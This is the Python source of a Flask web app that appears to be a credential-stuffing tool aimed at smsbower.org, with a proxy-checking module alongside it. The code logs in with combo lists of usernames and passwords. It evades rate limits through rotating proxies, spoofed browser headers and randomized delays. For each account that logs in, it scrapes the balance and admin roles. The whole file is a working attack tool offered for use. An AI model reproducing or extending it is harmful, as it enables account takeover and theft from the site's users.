from flask import Flask, render_template, request, jsonify, send_file, Response, session
import requests
from bs4 import BeautifulSoup
import time
import random
import os
import json
import threading
import queue
import uuid
from fake_useragent import UserAgent
from werkzeug.utils import secure_filename
import io
import csv
from datetime import datetime
import hashlib
import socket
import ssl
import http.client
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import concurrent.futures
import re

app = Flask(__name__)
app.secret_key = 'your-secret-key-change-in-production'
app.config['UPLOAD_FOLDER'] = 'uploads'
app.config['PROXY_FOLDER'] = 'proxies'
app.config['MAX_CONTENT_LENGTH'] = 16 * 1024 * 1024  # 16MB max

# Create directories if not exists
os.makedirs(app.config['UPLOAD_FOLDER'], exist_ok=True)
os.makedirs(app.config['PROXY_FOLDER'], exist_ok=True)

# Global variables
active_checkers = {}
checker_queue = queue.Queue()
proxy_check_queue = queue.Queue()
active_proxy_checkers = {}
proxy_test_results = {}

class AdvancedSession(requests.Session):
    def __init__(self, proxy=None, proxy_type='http'):
        super().__init__()
        self.last_request_time = 0
        self.request_count = 0
        self.proxy = proxy
        self.proxy_type = proxy_type
        
        # Custom retry strategy
        retry_strategy = Retry(
            total=2,
            backoff_factor=1,
            status_forcelist=[429, 500, 502, 503, 504],
            allowed_methods=["HEAD", "GET", "OPTIONS", "POST"]
        )
        adapter = HTTPAdapter(max_retries=retry_strategy, pool_connections=10, pool_maxsize=10)
        self.mount("http://", adapter)
        self.mount("https://", adapter)
        
        # Set proxy if provided
        if proxy:
            if proxy_type == 'http':
                self.proxies = {
                    'http': f'http://{proxy}',
                    'https': f'http://{proxy}'
                }
            elif proxy_type == 'https':
                self.proxies = {
                    'http': f'https://{proxy}',
                    'https': f'https://{proxy}'
                }
            elif proxy_type == 'socks4':
                self.proxies = {
                    'http': f'socks4://{proxy}',
                    'https': f'socks4://{proxy}'
                }
            elif proxy_type == 'socks5':
                self.proxies = {
                    'http': f'socks5://{proxy}',
                    'https': f'socks5://{proxy}'
                }
    
    def request(self, method, url, **kwargs):
        # Set default timeout if not provided
        if 'timeout' not in kwargs:
            kwargs['timeout'] = (10, 30)
        
        # Add random micro-delay before request
        time.sleep(random.uniform(0.1, 0.5))
        
        self.request_count += 1
        self.last_request_time = time.time()
        
        return super().request(method, url, **kwargs)

class ProxyManager:
    def __init__(self):
        self.proxies = []
        self.proxy_types = []
        self.proxy_status = []
        self.proxy_speeds = []
        self.proxy_responses = []
        self.current_index = 0
        self.proxy_mode = 'none'
        self.live_proxies = []
    
    def load_from_file(self, content, proxy_type='http'):
        """Load proxies from file content"""
        self.proxies = []
        self.proxy_types = []
        self.proxy_status = []
        self.proxy_speeds = []
        self.proxy_responses = []
        lines = content.strip().split('\n')
        
        for line in lines:
            line = line.strip()
            if line and not line.startswith('#'):
                proxy = self.normalize_proxy(line, proxy_type)
                if proxy:
                    self.proxies.append(proxy)
                    self.proxy_types.append(proxy_type)
                    self.proxy_status.append(None)
                    self.proxy_speeds.append(None)
                    self.proxy_responses.append(None)
        
        self.proxy_mode = proxy_type
        self.live_proxies = self.proxies.copy()
        return len(self.proxies)
    
    def load_mixed_proxies(self, content):
        """Load mixed proxies with auto-detection"""
        self.proxies = []
        self.proxy_types = []
        self.proxy_status = []
        self.proxy_speeds = []
        self.proxy_responses = []
        lines = content.strip().split('\n')
        
        for line in lines:
            line = line.strip()
            if line and not line.startswith('#'):
                if line.startswith('http://'):
                    proxy = line[7:]
                    self.proxies.append(proxy)
                    self.proxy_types.append('http')
                elif line.startswith('https://'):
                    proxy = line[8:]
                    self.proxies.append(proxy)
                    self.proxy_types.append('https')
                elif line.startswith('socks4://'):
                    proxy = line[9:]
                    self.proxies.append(proxy)
                    self.proxy_types.append('socks4')
                elif line.startswith('socks5://'):
                    proxy = line[10:]
                    self.proxies.append(proxy)
                    self.proxy_types.append('socks5')
                elif ':' in line:
                    self.proxies.append(line)
                    self.proxy_types.append('http')
                else:
                    continue
                
                self.proxy_status.append(None)
                self.proxy_speeds.append(None)
                self.proxy_responses.append(None)
        
        self.proxy_mode = 'mixed'
        self.live_proxies = self.proxies.copy()
        return len(self.proxies)
    
    def update_proxy_status(self, index, status, speed=None, response=None):
        """Update proxy status"""
        if 0 <= index < len(self.proxy_status):
            self.proxy_status[index] = status
            if speed is not None:
                self.proxy_speeds[index] = speed
            if response is not None:
                self.proxy_responses[index] = response
            
            # Update live proxies list
            if status:
                if self.proxies[index] not in self.live_proxies:
                    self.live_proxies.append(self.proxies[index])
            else:
                if self.proxies[index] in self.live_proxies:
                    self.live_proxies.remove(self.proxies[index])
    
    def get_live_proxies(self):
        """Get only working proxies"""
        return self.live_proxies
    
    def get_dead_proxies(self):
        """Get non-working proxies"""
        dead = []
        for i, status in enumerate(self.proxy_status):
            if status is False:
                dead.append(self.proxies[i])
        return dead
    
    def remove_dead_proxies(self):
        """Remove all non-working proxies"""
        new_proxies = []
        new_types = []
        new_status = []
        new_speeds = []
        new_responses = []
        
        for i, status in enumerate(self.proxy_status):
            if status is not False:
                new_proxies.append(self.proxies[i])
                new_types.append(self.proxy_types[i])
                new_status.append(status)
                new_speeds.append(self.proxy_speeds[i])
                new_responses.append(self.proxy_responses[i])
        
        self.proxies = new_proxies
        self.proxy_types = new_types
        self.proxy_status = new_status
        self.proxy_speeds = new_speeds
        self.proxy_responses = new_responses
        self.live_proxies = self.proxies.copy()
    
    def normalize_proxy(self, proxy_line, proxy_type='http'):
        """Normalize proxy format"""
        proxy_line = proxy_line.strip()
        
        if not proxy_line:
            return None
        
        # Remove protocol
        if proxy_line.startswith('http://'):
            proxy_line = proxy_line[7:]
        elif proxy_line.startswith('https://'):
            proxy_line = proxy_line[8:]
        elif proxy_line.startswith('socks4://'):
            proxy_line = proxy_line[9:]
        elif proxy_line.startswith('socks5://'):
            proxy_line = proxy_line[10:]
        
        # Remove path
        if '/' in proxy_line:
            proxy_line = proxy_line.split('/')[0]
        
        if ':' not in proxy_line:
            return None
        
        parts = proxy_line.split(':')
        if len(parts) >= 2:
            ip = parts[0]
            port = parts[1]
            if '?' in port:
                port = port.split('?')[0]
            try:
                int(port)
                return f"{ip}:{port}"
            except:
                return None
        
        return None
    
    def get_next_proxy(self):
        """Get next proxy in rotation"""
        if not self.proxies:
            return None, 'http'
        
        proxy = self.proxies[self.current_index]
        proxy_type = self.proxy_types[self.current_index]
        self.current_index = (self.current_index + 1) % len(self.proxies)
        return proxy, proxy_type
    
    def get_proxy_count(self):
        return len(self.proxies)
    
    def get_live_count(self):
        return len(self.live_proxies)
    
    def get_dead_count(self):
        return len(self.get_dead_proxies())
    
    def get_proxy_stats(self):
        stats = {
            'total': len(self.proxies),
            'live': len(self.live_proxies),
            'dead': len(self.get_dead_proxies()),
            'unknown': len([s for s in self.proxy_status if s is None]),
            'by_type': {}
        }
        
        for i, proxy_type in enumerate(self.proxy_types):
            if proxy_type in stats['by_type']:
                stats['by_type'][proxy_type]['total'] += 1
                if self.proxy_status[i] is True:
                    stats['by_type'][proxy_type]['live'] += 1
                elif self.proxy_status[i] is False:
                    stats['by_type'][proxy_type]['dead'] += 1
                else:
                    stats['by_type'][proxy_type]['unknown'] += 1
            else:
                stats['by_type'][proxy_type] = {
                    'total': 1,
                    'live': 1 if self.proxy_status[i] is True else 0,
                    'dead': 1 if self.proxy_status[i] is False else 0,
                    'unknown': 1 if self.proxy_status[i] is None else 0
                }
        
        return stats

class AccountChecker:
    def __init__(self, checker_id=None, proxy_manager=None, use_proxy=True):
        self.checker_id = checker_id or str(uuid.uuid4())
        self.DEV_INFO = "Dev:- @iittechnow"
        self.SUPPORT_INFO = "Support >>> https://t.me/IITTECH"
        self.BASE_URL = "https://smsbower.org"
        self.is_running = False
        self.proxy_manager = proxy_manager or ProxyManager()
        self.use_proxy = use_proxy
        self.current_progress = {
            'total': 0,
            'tested': 0,
            'valid': 0,
            'invalid': 0,
            'status': 'idle',
            'current_account': None,
            'use_proxy': use_proxy,
            'proxy_mode': self.proxy_manager.proxy_mode,
            'proxy_count': self.proxy_manager.get_proxy_count(),
            'live_proxies': self.proxy_manager.get_live_count(),
            'proxy_stats': self.proxy_manager.get_proxy_stats(),
            'results': []
        }
        self.rotate_every = 3
    
    def rotate_session(self):
        """Create new session with optional proxy"""
        proxy = None
        proxy_type = 'http'
        
        if self.use_proxy and self.proxy_manager and self.proxy_manager.proxy_mode != 'none':
            proxy, proxy_type = self.proxy_manager.get_next_proxy()
        
        return AdvancedSession(proxy=proxy, proxy_type=proxy_type)
    
    def get_dynamic_user_agent(self):
        try:
            ua = UserAgent()
            return ua.random
        except:
            chrome_versions = [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{}.0.0.0 Safari/537.36',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{}.0.0.0 Safari/537.36',
                'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{}.0.0.0 Safari/537.36'
            ]
            
            firefox_versions = [
                'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:{}.0) Gecko/20100101 Firefox/{}.0',
                'Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:{}.0) Gecko/20100101 Firefox/{}.0',
                'Mozilla/5.0 (X11; Linux x86_64; rv:{}.0) Gecko/20100101 Firefox/{}.0'
            ]
            
            if random.random() > 0.5:
                template = random.choice(chrome_versions)
                version = random.randint(100, 120)
                return template.format(version)
            else:
                template = random.choice(firefox_versions)
                version = random.randint(100, 120)
                return template.format(version, version)
    
    def get_advanced_headers(self, referer=None):
        accept_languages = [
            'en-US,en;q=0.9',
            'en-GB,en;q=0.8,en-US;q=0.7',
            'en-CA,en;q=0.9,fr;q=0.8',
            'en-AU,en;q=0.9'
        ]
        
        accept_encodings = [
            'gzip, deflate, br',
            'gzip, deflate',
            'gzip'
        ]
        
        chrome_version = random.randint(100, 120)
        platform = random.choice(['Windows', 'macOS', 'Linux'])
        
        headers = {
            'authority': 'smsbower.org',
            'accept': 'application/json, text/plain, */*',
            'accept-encoding': random.choice(accept_encodings),
            'accept-language': random.choice(accept_languages),
            'content-type': 'application/json',
            'origin': 'https://smsbower.org',
            'referer': referer or 'https://smsbower.org/',
            'sec-ch-ua': f'"Chromium";v="{chrome_version}", "Not A(Brand";v="24", "Google Chrome";v="{chrome_version}"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': f'"{platform}"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-origin',
            'user-agent': self.get_dynamic_user_agent(),
            'cache-control': 'no-cache',
            'pragma': 'no-cache',
        }
        
        return headers
    
    def add_human_like_delay(self, min_delay=2, max_delay=7):
        base_delay = random.uniform(min_delay, max_delay)
        if random.random() < 0.1:
            base_delay += random.uniform(3, 8)
        return base_delay
    
    def load_accounts_from_content(self, content):
        accounts = []
        lines = content.strip().split('\n')
        
        for line_num, line in enumerate(lines, 1):
            line = line.strip()
            if line and not line.startswith('#'):
                if ':' in line:
                    parts = line.split(':', 1)
                    if len(parts) == 2:
                        username, password = parts
                        accounts.append({
                            'username': username.strip(),
                            'password': password.strip(),
                            'line_number': line_num
                        })
        
        return accounts
    
    def test_account(self, username, password, session=None, attempt=1):
        if not session:
            session = self.rotate_session()
        
        login_data = {
            "login": username,
            "password": password
        }
        
        try:
            # Get login page for cookies
            home_headers = self.get_advanced_headers()
            home_response = session.get(
                self.BASE_URL, 
                headers=home_headers,
                allow_redirects=True
            )
            time.sleep(random.uniform(0.5, 1.5))
        except:
            pass
        
        headers = self.get_advanced_headers(referer=f"{self.BASE_URL}/")
        
        try:
            login_url = f"{self.BASE_URL}/login/process"
            
            time.sleep(random.uniform(0.2, 0.8))
            
            response = session.post(
                login_url, 
                headers=headers, 
                json=login_data, 
                timeout=30,
                allow_redirects=False
            )
            
            if response.status_code == 200:
                result = response.json()
                if result.get("status"):
                    time.sleep(random.uniform(1, 2.5))
                    
                    balance, roles = self.get_account_info(session)
                    
                    role_display = f"Is Partner: {'Yes' if roles.get('is-partner') else 'No'}"
                    role_display += f" | Is Client: {'Yes' if roles.get('is-client') else 'No'}"
                    role_display += f" | Is Admin: {'Yes' if roles.get('is-admin') else 'No'}"
                    role_display += f" | Is Mail Partner: {'Yes' if roles.get('is-mail-partner') else 'No'}"
                    
                    proxy_info = "No Proxy"
                    if hasattr(session, 'proxies') and session.proxies:
                        proxy_info = list(session.proxies.values())[0]
                    
                    proxy_type = getattr(session, 'proxy_type', 'http')
                    
                    return {
                        'success': True,
                        'username': username,
                        'password': password,
                        'balance': balance,
                        'roles': roles,
                        'proxy': proxy_info,
                        'proxy_type': proxy_type,
                        'role_display': role_display,
                        'message': 'Login successful',
                        'formatted': f"|{self.DEV_INFO} | {username} | {password} | Balance: {balance} loop | {role_display} | Proxy: {proxy_info} ({proxy_type.upper()}) |"
                    }
                else:
                    error_msg = result.get('message', 'Unknown error')
                    
                    if 'too many' in error_msg.lower() or 'rate limit' in error_msg.lower():
                        if attempt <= 3:
                            time.sleep(random.uniform(10, 20))
                            return self.test_account(username, password, session, attempt + 1)
                    
                    return {
                        'success': False,
                        'username': username,
                        'password': password,
                        'message': error_msg
                    }
            elif response.status_code == 429:
                if attempt <= 3:
                    wait_time = random.uniform(15, 30)
                    time.sleep(wait_time)
                    return self.test_account(username, password, self.rotate_session(), attempt + 1)
                return {
                    'success': False,
                    'username': username,
                    'password': password,
                    'message': f'Rate limited (HTTP 429)'
                }
            else:
                return {
                    'success': False,
                    'username': username,
                    'password': password,
                    'message': f'HTTP {response.status_code}'
                }
                
        except requests.exceptions.Timeout:
            if attempt <= 2:
                time.sleep(random.uniform(5, 10))
                return self.test_account(username, password, self.rotate_session(), attempt + 1)
            return {
                'success': False,
                'username': username,
                'password': password,
                'message': 'Connection timeout'
            }
        except requests.exceptions.ConnectionError:
            if attempt <= 2:
                time.sleep(random.uniform(5, 10))
                return self.test_account(username, password, self.rotate_session(), attempt + 1)
            return {
                'success': False,
                'username': username,
                'password': password,
                'message': 'Connection error'
            }
        except Exception as e:
            return {
                'success': False,
                'username': username,
                'password': password,
                'message': str(e)
            }
        finally:
            try:
                session.close()
            except:
                pass
    
    def get_account_info(self, session):
        try:
            time.sleep(random.uniform(1.5, 3))
            
            headers = self.get_advanced_headers()
            response = session.get(self.BASE_URL, headers=headers, timeout=30)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            balance = "Not found"
            balance_div = soup.find('div', class_='user-balance')
            if balance_div:
                balance = balance_div.get_text(strip=True)
            
            roles = {}
            profile_tag = soup.find('profile-action')
            if profile_tag:
                role_keys = ['is-partner', 'is-client', 'is-admin', 'is-mail-partner']
                for key in role_keys:
                    attr_name = f":{key}"
                    if attr_name in profile_tag.attrs:
                        value_str = profile_tag.attrs[attr_name].lower()
                        roles[key] = value_str == "true"
            
            return balance, roles
            
        except Exception as e:
            print(f"⚠️ Could not fetch account info: {e}")
            return "Error", {}
    
    def start_checking(self, wordlist_content, delay_min=3, delay_max=8):
        self.is_running = True
        self.current_progress = {
            'total': 0,
            'tested': 0,
            'valid': 0,
            'invalid': 0,
            'status': 'running',
            'current_account': None,
            'use_proxy': self.use_proxy,
            'proxy_mode': self.proxy_manager.proxy_mode,
            'proxy_count': self.proxy_manager.get_proxy_count(),
            'live_proxies': self.proxy_manager.get_live_count(),
            'proxy_stats': self.proxy_manager.get_proxy_stats(),
            'results': [],
            'valid_accounts': [],
            'invalid_accounts': []
        }
        
        accounts = self.load_accounts_from_content(wordlist_content)
        self.current_progress['total'] = len(accounts)
        
        current_session = None
        session_counter = 0
        
        for i, account in enumerate(accounts):
            if not self.is_running:
                self.current_progress['status'] = 'stopped'
                break
            
            self.current_progress['current_account'] = f"{account['username']}:{account['password']}"
            
            if session_counter % self.rotate_every == 0 or current_session is None:
                current_session = self.rotate_session()
                if i > 0:
                    rotation_delay = random.uniform(3, 6)
                    time.sleep(rotation_delay)
            
            result = self.test_account(account['username'], account['password'], current_session)
            
            if result['success']:
                self.current_progress['valid'] += 1
                self.current_progress['valid_accounts'].append(result)
            else:
                self.current_progress['invalid'] += 1
                self.current_progress['invalid_accounts'].append(result)
            
            self.current_progress['tested'] += 1
            self.current_progress['results'].append(result)
            
            checker_queue.put({
                'checker_id': self.checker_id,
                'progress': self.current_progress.copy()
            })
            
            if self.is_running and self.current_progress['tested'] < self.current_progress['total']:
                delay = self.add_human_like_delay(delay_min, delay_max)
                if random.random() < 0.05:
                    delay += random.uniform(5, 15)
                time.sleep(delay)
            
            session_counter += 1
        
        if self.is_running:
            self.current_progress['status'] = 'completed'
            checker_queue.put({
                'checker_id': self.checker_id,
                'progress': self.current_progress.copy(),
                'final': True
            })
        
        self.is_running = False
        
        if self.checker_id in active_checkers:
            del active_checkers[self.checker_id]
    
    def stop_checking(self):
        self.is_running = False
        self.current_progress['status'] = 'stopped'
        checker_queue.put({
            'checker_id': self.checker_id,
            'progress': self.current_progress.copy(),
            'stopped': True
        })

# Enhanced Proxy Checker Class with Custom Bots and URLs
class ProxyChecker:
    def __init__(self, checker_id=None):
        self.checker_id = checker_id or str(uuid.uuid4())
        self.is_running = False
        self.proxy_manager = ProxyManager()
        self.current_progress = {
            'total': 0,
            'tested': 0,
            'live': 0,
            'dead': 0,
            'status': 'idle',
            'current_proxy': None,
            'results': [],
            'live_proxies': [],
            'dead_proxies': [],
            'settings': {
                'max_workers': 20,
                'timeout': 10,
                'test_url': 'https://www.google.com',
                'use_custom_url': False,
                'custom_url': '',
                'check_content': False,
                'expected_text': ''
            }
        }
    
    def load_proxies(self, content, proxy_type='mixed'):
        """Load proxies from content"""
        if proxy_type == 'mixed':
            count = self.proxy_manager.load_mixed_proxies(content)
        else:
            count = self.proxy_manager.load_from_file(content, proxy_type)
        return count
    
    def test_single_proxy(self, proxy, proxy_type, test_url='https://www.google.com', timeout=10, 
                         check_content=False, expected_text=''):
        """Test a single proxy with custom settings"""
        start_time = time.time()
        
        try:
            # Format proxy URL
            if proxy_type == 'http':
                proxy_url = f'http://{proxy}'
            elif proxy_type == 'https':
                proxy_url = f'https://{proxy}'
            elif proxy_type == 'socks4':
                proxy_url = f'socks4://{proxy}'
            elif proxy_type == 'socks5':
                proxy_url = f'socks5://{proxy}'
            else:
                proxy_url = f'http://{proxy}'
            
            proxies = {
                'http': proxy_url,
                'https': proxy_url
            }
            
            # Custom headers
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate, br',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
                'Cache-Control': 'max-age=0'
            }
            
            # Test proxy
            response = requests.get(
                test_url, 
                proxies=proxies, 
                timeout=timeout,
                headers=headers,
                verify=False  # Allow self-signed certificates
            )
            end_time = time.time()
            speed = round(end_time - start_time, 2)
            
            # Check if response is successful
            if response.status_code == 200:
                content_check_passed = True
                if check_content and expected_text:
                    content_check_passed = expected_text.lower() in response.text.lower()
                
                if content_check_passed:
                    # Extract IP from response if possible
                    ip_address = None
                    try:
                        if 'json' in response.headers.get('content-type', '').lower():
                            data = response.json()
                            ip_address = data.get('ip') or data.get('origin') or data.get('client-ip')
                        else:
                            # Try to extract IP from text
                            ip_pattern = r'\b(?:\d{1,3}\.){3}\d{1,3}\b'
                            ips = re.findall(ip_pattern, response.text)
                            if ips:
                                ip_address = ips[0]
                    except:
                        pass
                    
                    return {
                        'proxy': proxy,
                        'proxy_type': proxy_type,
                        'status': True,
                        'speed': speed,
                        'ip_address': ip_address,
                        'response_code': response.status_code,
                        'content_length': len(response.content),
                        'test_url': test_url,
                        'message': f'Working ({speed}s) | Status: {response.status_code}',
                        'full_response': response.text[:200] if len(response.text) > 200 else response.text
                    }
                else:
                    return {
                        'proxy': proxy,
                        'proxy_type': proxy_type,
                        'status': False,
                        'speed': speed,
                        'ip_address': None,
                        'response_code': response.status_code,
                        'content_length': len(response.content),
                        'test_url': test_url,
                        'message': f'Content check failed ({speed}s)',
                        'full_response': response.text[:100]
                    }
            else:
                return {
                    'proxy': proxy,
                    'proxy_type': proxy_type,
                    'status': False,
                    'speed': speed,
                    'ip_address': None,
                    'response_code': response.status_code,
                    'content_length': len(response.content),
                    'test_url': test_url,
                    'message': f'HTTP {response.status_code} ({speed}s)',
                    'full_response': None
                }
                
        except requests.exceptions.Timeout:
            end_time = time.time()
            speed = round(end_time - start_time, 2)
            return {
                'proxy': proxy,
                'proxy_type': proxy_type,
                'status': False,
                'speed': speed,
                'ip_address': None,
                'response_code': 0,
                'content_length': 0,
                'test_url': test_url,
                'message': f'Timeout ({speed}s)',
                'full_response': None
            }
        except requests.exceptions.ConnectionError:
            end_time = time.time()
            speed = round(end_time - start_time, 2)
            return {
                'proxy': proxy,
                'proxy_type': proxy_type,
                'status': False,
                'speed': speed,
                'ip_address': None,
                'response_code': 0,
                'content_length': 0,
                'test_url': test_url,
                'message': f'Connection failed ({speed}s)',
                'full_response': None
            }
        except requests.exceptions.SSLError:
            end_time = time.time()
            speed = round(end_time - start_time, 2)
            return {
                'proxy': proxy,
                'proxy_type': proxy_type,
                'status': False,
                'speed': speed,
                'ip_address': None,
                'response_code': 0,
                'content_length': 0,
                'test_url': test_url,
                'message': f'SSL Error ({speed}s)',
                'full_response': None
            }
        except Exception as e:
            end_time = time.time()
            speed = round(end_time - start_time, 2)
            return {
                'proxy': proxy,
                'proxy_type': proxy_type,
                'status': False,
                'speed': speed,
                'ip_address': None,
                'response_code': 0,
                'content_length': 0,
                'test_url': test_url,
                'message': f'Error: {str(e)[:50]} ({speed}s)',
                'full_response': None
            }
    
    def start_checking(self, max_workers=20, timeout=10, test_url='https://www.google.com', 
                      use_custom_url=False, custom_url='', check_content=False, expected_text=''):
        """Start checking all proxies with custom settings"""
        self.is_running = True
        
        # Update settings
        self.current_progress['settings'] = {
            'max_workers': max_workers,
            'timeout': timeout,
            'test_url': test_url,
            'use_custom_url': use_custom_url,
            'custom_url': custom_url,
            'check_content': check_content,
            'expected_text': expected_text
        }
        
        # Use custom URL if specified
        actual_test_url = custom_url if use_custom_url and custom_url else test_url
        
        self.current_progress.update({
            'total': len(self.proxy_manager.proxies),
            'tested': 0,
            'live': 0,
            'dead': 0,
            'status': 'running',
            'current_proxy': None,
            'results': [],
            'live_proxies': [],
            'dead_proxies': []
        })
        
        # Send initial progress
        proxy_check_queue.put({
            'checker_id': self.checker_id,
            'progress': self.current_progress.copy()
        })
        
        # Use ThreadPoolExecutor for concurrent checking
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = []
            
            for i, (proxy, proxy_type) in enumerate(zip(self.proxy_manager.proxies, self.proxy_manager.proxy_types)):
                if not self.is_running:
                    break
                
                # Submit proxy test task
                future = executor.submit(
                    self.test_single_proxy, 
                    proxy, 
                    proxy_type, 
                    actual_test_url, 
                    timeout,
                    check_content,
                    expected_text
                )
                futures.append((i, future))
                
                # Small delay to avoid overwhelming
                time.sleep(0.05)
            
            # Process results as they complete
            for i, future in futures:
                if not self.is_running:
                    break
                
                try:
                    result = future.result(timeout=timeout + 5)
                    
                    # Update proxy manager
                    self.proxy_manager.update_proxy_status(i, result['status'], result['speed'], result)
                    
                    # Update progress
                    self.current_progress['tested'] += 1
                    self.current_progress['current_proxy'] = f"{result['proxy']} ({result['proxy_type'].upper()})"
                    
                    if result['status']:
                        self.current_progress['live'] += 1
                        self.current_progress['live_proxies'].append(result)
                    else:
                        self.current_progress['dead'] += 1
                        self.current_progress['dead_proxies'].append(result)
                    
                    self.current_progress['results'].append(result)
                    
                    # Send progress update
                    proxy_check_queue.put({
                        'checker_id': self.checker_id,
                        'progress': self.current_progress.copy()
                    })
                    
                except Exception as e:
                    print(f"Error testing proxy {i}: {e}")
                    # Mark as failed
                    self.proxy_manager.update_proxy_status(i, False, None)
                    self.current_progress['tested'] += 1
                    self.current_progress['dead'] += 1
        
        if self.is_running:
            self.current_progress['status'] = 'completed'
            proxy_check_queue.put({
                'checker_id': self.checker_id,
                'progress': self.current_progress.copy(),
                'final': True
            })
        
        # Store results globally
        proxy_test_results[self.checker_id] = {
            'results': self.current_progress['results'],
            'live_proxies': self.current_progress['live_proxies'],
            'dead_proxies': self.current_progress['dead_proxies'],
            'stats': {
                'total': self.current_progress['total'],
                'live': self.current_progress['live'],
                'dead': self.current_progress['dead']
            },
            'settings': self.current_progress['settings']
        }
        
        self.is_running = False
        
        if self.checker_id in active_proxy_checkers:
            del active_proxy_checkers[self.checker_id]
    
    def stop_checking(self):
        self.is_running = False
        self.current_progress['status'] = 'stopped'
        proxy_check_queue.put({
            'checker_id': self.checker_id,
            'progress': self.current_progress.copy(),
            'stopped': True
        })

# Routes
@app.route('/')
def index():
    return render_template('index.html',
                         dev_info="Dev:- @iittechnow",
                         support_info="Support >>> https://t.me/IITTECH")

@app.route('/api/start-checking', methods=['POST'])
def start_checking():
    data = request.json
    wordlist = data.get('wordlist', '').strip()
    delay_min = data.get('delay_min', 3)
    delay_max = data.get('delay_max', 8)
    use_proxy = data.get('use_proxy', True)
    proxy_mode = data.get('proxy_mode', 'none')
    proxy_content = data.get('proxy_content', '')
    proxy_api_url = data.get('proxy_api_url', '')
    
    if not wordlist:
        return jsonify({
            'success': False,
            'message': 'Wordlist is empty',
            'checker_id': None
        })
    
    # Create proxy manager
    proxy_manager = ProxyManager()
    
    if use_proxy and proxy_mode != 'none':
        if proxy_mode == 'mixed' and proxy_content:
            proxy_count = proxy_manager.load_mixed_proxies(proxy_content)
            if proxy_count == 0:
                return jsonify({
                    'success': False,
                    'message': 'No valid proxies found in file',
                    'checker_id': None
                })
        elif proxy_mode in ['http', 'https', 'socks4', 'socks5'] and proxy_content:
            proxy_count = proxy_manager.load_from_file(proxy_content, proxy_mode)
            if proxy_count == 0:
                return jsonify({
                    'success': False,
                    'message': f'No valid {proxy_mode.upper()} proxies found in file',
                    'checker_id': None
                })
        elif proxy_mode in ['http', 'socks4', 'socks5'] and proxy_api_url:
            try:
                response = requests.get(proxy_api_url, timeout=10)
                if response.status_code == 200:
                    proxy_count = proxy_manager.load_mixed_proxies(response.text)
                else:
                    proxy_count = 0
            except:
                proxy_count = 0
            
            if proxy_count == 0:
                return jsonify({
                    'success': False,
                    'message': f'Could not load {proxy_mode.upper()} proxies from API',
                    'checker_id': None
                })
        elif proxy_mode == 'none':
            proxy_manager.proxy_mode = 'none'
        else:
            return jsonify({
                'success': False,
                'message': 'Invalid proxy configuration',
                'checker_id': None
            })
    else:
        proxy_manager.proxy_mode = 'none'
    
    # Create new checker
    checker = AccountChecker(proxy_manager=proxy_manager, use_proxy=use_proxy)
    active_checkers[checker.checker_id] = checker
    
    # Start checking in background thread
    thread = threading.Thread(
        target=checker.start_checking,
        args=(wordlist, delay_min, delay_max)
    )
    thread.daemon = True
    thread.start()
    
    proxy_info = f"Using {proxy_manager.get_live_count()}/{proxy_manager.get_proxy_count()} live proxies" if use_proxy and proxy_mode != 'none' else "No proxy"
    
    return jsonify({
        'success': True,
        'message': f'Checker started successfully. {proxy_info}',
        'checker_id': checker.checker_id
    })

@app.route('/api/start-proxy-check', methods=['POST'])
def start_proxy_check():
    data = request.json
    proxy_content = data.get('proxy_content', '').strip()
    proxy_type = data.get('proxy_type', 'mixed')
    max_workers = data.get('max_workers', 20)
    timeout = data.get('timeout', 10)
    test_url = data.get('test_url', 'https://www.google.com')
    use_custom_url = data.get('use_custom_url', False)
    custom_url = data.get('custom_url', '').strip()
    check_content = data.get('check_content', False)
    expected_text = data.get('expected_text', '').strip()
    
    if not proxy_content:
        return jsonify({
            'success': False,
            'message': 'Proxy list is empty',
            'checker_id': None
        })
    
    # Validate max workers
    if max_workers < 1:
        max_workers = 1
    elif max_workers > 500:  # Maximum limit
        max_workers = 500
    
    # Validate timeout
    if timeout < 1:
        timeout = 1
    elif timeout > 60:
        timeout = 60
    
    # Validate URLs
    if use_custom_url and custom_url:
        if not custom_url.startswith(('http://', 'https://')):
            return jsonify({
                'success': False,
                'message': 'Custom URL must start with http:// or https://',
                'checker_id': None
            })
        test_url = custom_url
    elif not test_url.startswith(('http://', 'https://')):
        test_url = 'https://www.google.com'
    
    # Create proxy checker
    proxy_checker = ProxyChecker()
    active_proxy_checkers[proxy_checker.checker_id] = proxy_checker
    
    # Load proxies
    proxy_count = proxy_checker.load_proxies(proxy_content, proxy_type)
    
    if proxy_count == 0:
        return jsonify({
            'success': False,
            'message': 'No valid proxies found',
            'checker_id': None
        })
    
    # Start checking in background thread
    thread = threading.Thread(
        target=proxy_checker.start_checking,
        args=(max_workers, timeout, test_url, use_custom_url, custom_url, check_content, expected_text)
    )
    thread.daemon = True
    thread.start()
    
    url_info = custom_url if use_custom_url and custom_url else test_url
    
    return jsonify({
        'success': True,
        'message': f'Proxy checker started. Testing {proxy_count} proxies with {max_workers} bots on {url_info}',
        'checker_id': proxy_checker.checker_id,
        'proxy_count': proxy_count,
        'max_workers': max_workers,
        'test_url': test_url
    })

@app.route('/api/stop-proxy-check', methods=['POST'])
def stop_proxy_check():
    data = request.json
    checker_id = data.get('checker_id')
    
    if not checker_id or checker_id not in active_proxy_checkers:
        return jsonify({
            'success': False,
            'message': 'Proxy checker not found or already stopped'
        })
    
    proxy_checker = active_proxy_checkers[checker_id]
    proxy_checker.stop_checking()
    
    return jsonify({
        'success': True,
        'message': 'Proxy checker stopped successfully'
    })

